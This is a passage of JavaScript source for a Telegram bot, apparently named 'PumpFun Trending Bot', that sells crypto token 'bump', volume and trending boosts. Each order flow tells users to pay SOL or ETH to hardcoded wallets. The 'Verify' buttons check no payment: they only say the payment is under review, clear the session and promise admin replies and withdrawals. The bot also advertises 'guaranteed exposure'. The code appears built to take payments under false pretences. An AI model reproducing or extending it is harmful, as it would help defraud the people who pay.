    ctx.session.cameFromWithdrawal = true; // ⬅️ ADD THIS
    ctx.session.withdrawalStep = null;
    delete ctx.session.withdrawalTx;
    delete ctx.session.withdrawalWallet;
    
  }, 2000);
  
  return;
}

// Handle support message input (add to message handler)
if (ctx.session.waitingForSupportMessage) {
  const userId = ctx.from.id;
  const userMessage = text;
  
  // Store the support request with user ID
  if (!ctx.session.supportRequests) {
    ctx.session.supportRequests = [];
  }
  ctx.session.supportRequests.push({
    userId: userId,
    message: userMessage,
    timestamp: new Date().toISOString(),
    username: ctx.from.username || 'No username',
    name: `${ctx.from.first_name} ${ctx.from.last_name || ''}`
  });
  
  // Forward the support message to admin with REPLY capability
  try {
    const userInfo = `
👤 New Support Request
• User: @${ctx.from.username || 'No username'} (${ctx.from.first_name} ${ctx.from.last_name || ''})
• User ID: ${userId}
• Message: ${userMessage}

⏰ Time: ${new Date().toLocaleString()}

💬 To reply, use:
/reply_${userId} your message here
    `.trim();
    
    await bot.telegram.sendMessage(ADMIN_ID, userInfo);
  } catch (error) {
    console.log('Failed to send support message to admin:', error.message);
  }
  
  await deletePreviousMessages(ctx);
  
  const message = await ctx.reply(
    '❇️ YOU WILL BE GIVEN REPLYS DIRECTLY FROM THE ADMINISTRATORS IN FEW MINUTES\n\n' +
    'IF YOU DIDN\'T MANAGE TO GET ANY REPLIES WITHIN THE PERIOD OF 5 MINUTES PLEASE CONTACT OUR SUPPORT DIRECTLY @Bot_Support_001',
    {
      reply_markup: {
        inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
      }
    }
  );
  storeMessageId(ctx, message.message_id);
  
  ctx.session.waitingForSupportMessage = false;
  return;
}

    // Handle deposit amount
    if (ctx.session.awaitingDepositAmount) {
      const amount = parseFloat(text);
      if (isNaN(amount) || amount < 0.2 || amount > 1000) {
        await ctx.reply('⚠️ Enter valid amount (0.2-1000 SOL):');
        return;
      }
      ctx.session.awaitingDepositAmount = false;
      await ctx.reply(
        `💳 Deposit ${amount} SOL to:\n\n` +
        '\`7vmXxn2J8DdGGTGX1S6UTF11gjLqjmHaSi2edEEBArqy\`\n\n' +
        'Use /sent after payment.',
        { parse_mode: 'Markdown' }
      );
      return;
    }

    // Handle support messages
    if (ctx.session.awaitingSupportMessage) {
      ctx.session.awaitingSupportMessage = false;
      await ctx.reply('✅ Message sent to support!');
      return;
    }

  } catch (error) {
    console.log('Message handler error:', error.message);
  }
});

// ===== CONFIRM BUMP PROJECT =====
bot.action('confirm_bump_project', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const { bumpAmount, tokenInfo } = ctx.session;
    const bumpOption = bumpOptions[ctx.session.currentOrder];
    
    if (!bumpOption || !tokenInfo) {
      await ctx.reply('❌ Session expired. Please start over.');
      return;
    }

    await ctx.replyWithPhoto(
      { url: bumpOption.image },
      {
        caption: `✅Token Successful Added✅\n\n` +
          `⚡️Bump Boost Order Confirmed\n\n` +
          `One last Step: Payment Required\n\n` +
          `⏰ Please complete the one time fee payment of ${bumpAmount} SOL to the following wallet address:\n\n` +
          `Wallet:\n` +
          `\`7vmXxn2J8DdGGTGX1S6UTF11gjLqjmHaSi2edEEBArqy\`\n` +
          `(Tap to copy)\n\n` +
          `Once Payment is been completed within the given timeframe, kindly click below to verify your Payment with your TX•`,
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[{ text: '✅ Verify', callback_data: 'verify_bump_payment' }]]
        }
      }
    );
  } catch (error) {
    console.log('Confirm bump project error:', error.message);
  }
});

// ===== VERIFY BUMP PAYMENT =====
bot.action('verify_bump_payment', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await ctx.reply('Click here to verify 👇', {
      reply_markup: {
        inline_keyboard: [[{ text: '✅ Verify', callback_data: 'final_verify_bump' }]]
      }
    });
  } catch (error) {
    console.log('Verify bump payment error:', error.message);
  }
});

// ===== FINAL VERIFY BUMP =====
bot.action('final_verify_bump', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await ctx.replyWithMarkdown(`* Your payment is being reviewed. Kindly wait 5 minutes for the confirmation to reflect.*`);
    
    await ctx.replyWithMarkdown(
      `*Please Note:* If your payment is not confirmed within 5 minutes, kindly navigate to the Menu and submit a withdrawal request.`,
      {
        reply_markup: {
          inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
        }
      }
    );

    // Clear session
    ctx.session = {};
  } catch (error) {
    console.log('Final verify bump error:', error.message);
  }
});

// ===== CONFIRM VOLUME PROJECT =====
bot.action('confirm_volume_project', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const { tokenInfo } = ctx.session;
    const pkg = volumePackages[ctx.session.currentOrder];
    
    if (!pkg || !tokenInfo) {
      const message = await ctx.reply('❌ Session expired. Please start over.');
      storeMessageId(ctx, message.message_id);
      return;
    }

    const message = await ctx.replyWithPhoto(
      { url: pkg.image },
      {
        caption: `✅Volume Boost Package Added✅\n\n` +
          `🧪Volume Boost Order Confirmed\n\n` +
          `📊 *Package Details*\n` +
          `• Package: ${pkg.name}\n` +
          `• Estimated Volume: ${pkg.volume}\n` +
          `• Price: ${pkg.sol} SOL\n\n` +
          `🟢 Final Step: Payment\n\n` +
          `Please complete a one-time payment of *${pkg.sol} SOL* to the wallet below:\n\n` +
          `Wallet:\n` +
          `\`7vmXxn2J8DdGGTGX1S6UTF11gjLqjmHaSi2edEEBArqy\`\n` +
          `(Tap to copy)\n\n` +
          `Once payment is completed, click below to verify.`,
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[{ text: '✅ Verify', callback_data: 'verify_volume_payment' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Confirm volume project error:', error.message);
  }
});

// ===== VERIFY VOLUME PAYMENT =====
bot.action('verify_volume_payment', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const message = await ctx.reply('Click here to verify 👇', {
      reply_markup: {
        inline_keyboard: [[{ text: '✅ Verify', callback_data: 'final_verify_volume' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Verify volume payment error:', error.message);
  }
});

// ===== FINAL VERIFY VOLUME =====
bot.action('final_verify_volume', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    await ctx.replyWithMarkdown(`* Your payment is being reviewed. Kindly wait 5 minutes for the confirmation to reflect.*`);
    
    const message = await ctx.replyWithMarkdown(
      `*Please Note:* If your payment is not confirmed within 5 minutes, kindly navigate to the Menu and submit a withdrawal request.`,
      {
        reply_markup: {
          inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);

    // Clear session
    ctx.session = {};
  } catch (error) {
    console.log('Final verify volume error:', error.message);
  }
});

// ===== CONFIRM SOL TREND =====
bot.action('confirm_sol_trend', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const { trendAmount, tokenInfo } = ctx.session;
    const pkg = solTrendingPackages[ctx.session.currentOrder];
    
    if (!pkg || !tokenInfo) {
      const message = await ctx.reply('❌ Session expired. Please start over.');
      storeMessageId(ctx, message.message_id);
      return;
    }

    const message = await ctx.reply(
      `💹Trending Boost Order Confirmed\n\n` +
      `One last Step: Payment Required\n\n` +
      `⏰ Please complete the one time fee payment of ${trendAmount} to the following wallet address:\n\n` +
      `Wallet:\n` +
      `\`7vmXxn2J8DdGGTGX1S6UTF11gjLqjmHaSi2edEEBArqy\`\n` +
      `(Tap to copy)\n\n` +
      `Once Payment is been completed within the given timeframe, kindly click below to verify your Payment with your TX•`,
      {
        parse_mode: 'Markdown',
        reply_markup: {
          inline_keyboard: [[{ text: '✅ Verify', callback_data: 'verify_sol_trend_payment' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Confirm SOL trend error:', error.message);
  }
});

// ===== VERIFY SOL TREND PAYMENT =====
bot.action('verify_sol_trend_payment', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const message = await ctx.reply('Click here to verify 👇', {
      reply_markup: {
        inline_keyboard: [[{ text: '✅ Verify', callback_data: 'final_verify_sol_trend' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Verify SOL trend payment error:', error.message);
  }
});

// ===== FINAL VERIFY SOL TREND =====
bot.action('final_verify_sol_trend', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    await ctx.replyWithMarkdown(`* Your payment is being reviewed. Kindly wait 5 minutes for the confirmation to reflect.*`);
    
    const message = await ctx.replyWithMarkdown(
      `*Please Note:* If your payment is not confirmed within 5 minutes, kindly navigate to the Menu and submit a withdrawal request.`,
      {
        reply_markup: {
          inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);

    // Clear session
    ctx.session = {};
  } catch (error) {
    console.log('Final verify SOL trend error:', error.message);
  }
});

// ===== CONFIRM ETH TREND =====
bot.action('confirm_eth_trend', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const { trendAmount, trendPackage, trendDuration } = ctx.session;
    const pkg = ethTrendingPackages[ctx.session.currentOrder];
    
    if (!pkg) {
      const message = await ctx.reply('❌ Session expired. Please start over.');
      storeMessageId(ctx, message.message_id);
      return;
    }

    const message = await ctx.reply(
      `[🗒]\n` +
      `🔵 ETH Trending Confirmed\n\n` +
      `✅ ${trendPackage} has been added.\n\n` +
      `📊 Package Details\n` +
      `• Package: ${trendPackage}\n` +
      `• Duration: ${trendDuration}\n` +
      `• Price: ${trendAmount}\n\n` +
      `🟢 Final Step: Payment\n\n` +
      `Please complete payment of ${trendAmount} to the wallet below:\n\n` +
      `Wallet\n` +
      `\`0xdada8eda698b0a4ceac512fcfdad78c9918f0838\`\n\n` +
      `(Tap to copy)\n\n` +
      `Once payment is received, your ETH trending will be activated.\n\n` +
      `Once Payment is been completed within the given timeframe, kindly click below to verify your Payment with your TX•`,
      {
	parse_mode: 'Markdown', // ⬅️ Added Markdown parsing
        reply_markup: {
          inline_keyboard: [[{ text: '✅ Verify', callback_data: 'verify_eth_trend_payment' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Confirm ETH trend error:', error.message);
  }
});

// ===== VERIFY ETH TREND PAYMENT =====
bot.action('verify_eth_trend_payment', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const message = await ctx.reply('Click here to verify 👇', {
      reply_markup: {
        inline_keyboard: [[{ text: '✅ Verify', callback_data: 'final_verify_eth_trend' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Verify ETH trend payment error:', error.message);
  }
});

// ===== FINAL VERIFY ETH TREND =====
bot.action('final_verify_eth_trend', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    await ctx.replyWithMarkdown(`* Your payment is being reviewed. Kindly wait 5 minutes for the confirmation to reflect.*`);
    
    const message = await ctx.replyWithMarkdown(
      `*Please Note:* If your payment is not confirmed within 5 minutes, kindly navigate to the Menu and submit a withdrawal request.`,
      {
        reply_markup: {
          inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);

    // Clear session
    ctx.session = {};
  } catch (error) {
    console.log('Final verify ETH trend error:', error.message);
  }
});

// ===== CONFIRM PUMPFUN TREND =====
bot.action('confirm_pumpfun_trend', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const { trendAmount } = ctx.session;
    
    const message = await ctx.reply(
      `💹Trending Boost Order Confirmed\n\n` +
      `One last Step: Payment Required\n\n` +
      `⏰ Please complete the one time fee payment of ${trendAmount} to the following wallet address:\n\n` +
      `Wallet:\n` +
      `\`7vmXxn2J8DdGGTGX1S6UTF11gjLqjmHaSi2edEEBArqy\`\n` +
      `(Tap to copy)\n\n` +
      `Once Payment is been completed within the given timeframe, kindly click below to verify your Payment with your TX•`,
      {
        reply_markup: {
          inline_keyboard: [[{ text: '✅ Verify', callback_data: 'verify_pumpfun_trend_payment' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Confirm Pumpfun trend error:', error.message);
  }
});

// ===== VERIFY PUMPFUN TREND PAYMENT =====
bot.action('verify_pumpfun_trend_payment', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    const message = await ctx.reply('Click here to verify 👇', {
      reply_markup: {
        inline_keyboard: [[{ text: '✅ Verify', callback_data: 'final_verify_pumpfun_trend' }]]
      }
    });
    storeMessageId(ctx, message.message_id);
  } catch (error) {
    console.log('Verify Pumpfun trend payment error:', error.message);
  }
});

// ===== FINAL VERIFY PUMPFUN TREND =====
bot.action('final_verify_pumpfun_trend', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    await ctx.replyWithMarkdown(`* Your payment is being reviewed. Kindly wait 5 minutes for the confirmation to reflect.*`);
    
    const message = await ctx.replyWithMarkdown(
      `*Please Note:* If your payment is not confirmed within 5 minutes, kindly navigate to the Menu and submit a withdrawal request.`,
      {
        reply_markup: {
          inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
        }
      }
    );
    storeMessageId(ctx, message.message_id);

    // Clear session
    ctx.session = {};
  } catch (error) {
    console.log('Final verify Pumpfun trend error:', error.message);
  }
});

// ===== BACK BUTTON HANDLER =====
bot.action('back_main', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    // Go back to main menu
    return bot.start(ctx);
  } catch (error) {
    console.log('Back error:', error.message);
  }
});

// ===== CANCEL HANDLER =====
bot.action('cancel', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    await ctx.reply('❌ Operation cancelled.', {
      reply_markup: {
        inline_keyboard: [[{ text: '🔝 Main Menu', callback_data: 'main_menu' }]]
      }
    });
  } catch (error) {
    console.log('Cancel error:', error.message);
  }
});

// ===== MAIN MENU HANDLER =====
bot.action('main_menu', async (ctx) => {
  try {
    await ctx.answerCbQuery();
    await deletePreviousMessages(ctx);
    // Clear session and start fresh
    ctx.session = {};
    return bot.start(ctx);
  } catch (error) {
    console.log('Main menu error:', error.message);
  }
});

// ===== OTHER SECTIONS (Placeholders) =====
const otherSections = [
  'support'
];

otherSections.forEach(section => {
  bot.action(section, async (ctx) => {
    try {
      await ctx.answerCbQuery();
      await ctx.reply(`🔄 ${section.replace('_', ' ').toUpperCase()} - Coming soon!`, {
        reply_markup: {
          inline_keyboard: [[{ text: '🔙 Back', callback_data: 'main_menu' }]]
        }
      });
    } catch (error) {
      console.log(`${section} error:`, error.message);
    }
  });
});

// ===== GLOBAL PHOTO HANDLER =====
bot.on('photo', async (ctx) => {
  console.log('=== GLOBAL PHOTO HANDLER TRIGGERED ===');
  console.log('Session state:', {
    waitingForBanner: ctx.session.waitingForBanner,
    orderType: ctx.session.orderType
  });
  
  // Check if this is a DEX trend banner photo
  if (ctx.session.waitingForBanner && ctx.session.orderType === 'dex_trend') {
    console.log('✅ Processing DEX trend banner photo');
    
    // User sent a photo as banner
    const photo = ctx.message.photo[ctx.message.photo.length - 1];
    ctx.session.banner = {
      type: 'photo',
      file_id: photo.file_id,
      caption: ctx.message.caption || ''
    };
    ctx.session.waitingForBanner = false;
    
    // Now show the SOL TREND MENU directly
    await deletePreviousMessages(ctx);
    const message = await ctx.reply(
      '*🟢Discover the Power of Trending!*\n\n' +
      'Ready to boost your project\'s visibility? Trending offers guaranteed exposure, increased attention through milestone and uptrend alerts, and much more!\n\n' +
      '🟢A paid boost guarantees you a spot in our daily livestream (AMA)!\n\n' +
      '➔ Please choose SOL Trending or Pump Fun Trending to start:\n\n' +
      '---',
      {
        reply_markup: {
          inline_keyboard: [
            [{ text: '🔻 TOP 6 🔻', callback_data: 'no_action' }],
            [
              { text: '⏳ 5 Hours | 2 SOL', callback_data: 'sol_5hr' },
              { text: '⏳ 7 Hours | 3.5 SOL', callback_data: 'sol_7hr' }
            ],
            [
              { text: '⏳ 12 Hours | 7 SOL', callback_data: 'sol_12hr' },
              { text: '⏳ 18 Hours | 10 SOL', callback_data: 'sol_18hr' }
            ],
            [
              { text: '⏳ 24 Hours | 15 SOL', callback_data: 'sol_24hr' },
              { text: '⏳ 32 Hours | 22 SOL', callback_data: 'sol_32hr' }
            ],
            [
              { text: '🔙 Back', callback_data: 'dex_trend' },
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  } else {
    console.log('❌ Photo received but not for DEX trend');
    // Ignore photos that aren't for DEX trend banners
  }
});

// ===== UNIVERSAL MEDIA HANDLER =====
bot.on('message', async (ctx) => {
  // Check if it's a photo message
  if (ctx.message.photo && ctx.session.waitingForBanner && ctx.session.orderType === 'dex_trend') {
    console.log('✅ UNIVERSAL HANDLER: DEX trend photo detected');
    
    const photo = ctx.message.photo[ctx.message.photo.length - 1];
    ctx.session.banner = {
      type: 'photo', 
      file_id: photo.file_id,
      caption: ctx.message.caption || ''
    };
    ctx.session.waitingForBanner = false;
    
    await deletePreviousMessages(ctx);
    const message = await ctx.reply(
      '*🟢Discover the Power of Trending!*\n\n' +
      'Ready to boost your project\'s visibility? Trending offers guaranteed exposure, increased attention through milestone and uptrend alerts, and much more!\n\n' +
      '🟢A paid boost guarantees you a spot in our daily livestream (AMA)!\n\n' +
      '➔ Please choose SOL Trending or Pump Fun Trending to start:\n\n' +
      '---',
      {
        reply_markup: {
          inline_keyboard: [
            [{ text: '🔻 TOP 6 🔻', callback_data: 'no_action' }],
            [
              { text: '⏳ 5 Hours | 2 SOL', callback_data: 'sol_5hr' },
              { text: '⏳ 7 Hours | 3.5 SOL', callback_data: 'sol_7hr' }
            ],
            [
              { text: '⏳ 12 Hours | 7 SOL', callback_data: 'sol_12hr' },
              { text: '⏳ 18 Hours | 10 SOL', callback_data: 'sol_18hr' }
            ],
            [
              { text: '⏳ 24 Hours | 15 SOL', callback_data: 'sol_24hr' },
              { text: '⏳ 32 Hours | 22 SOL', callback_data: 'sol_32hr' }
            ],
            [
              { text: '🔙 Back', callback_data: 'dex_trend' },
              { text: '🔝 Main Menu', callback_data: 'main_menu' }
            ]
          ]
        }
      }
    );
    storeMessageId(ctx, message.message_id);
  }
});

// ===== LAUNCH BOT =====
bot.launch().then(() => {
  console.log('🚀 PumpFun Trending Bot is running...');
}).catch(err => {
  console.error('❌ Bot failed to start:', err);
});

// Graceful shutdown
process.once('SIGINT', () => bot.stop('SIGINT'));
process.once('SIGTERM', () => bot.stop('SIGTERM'));
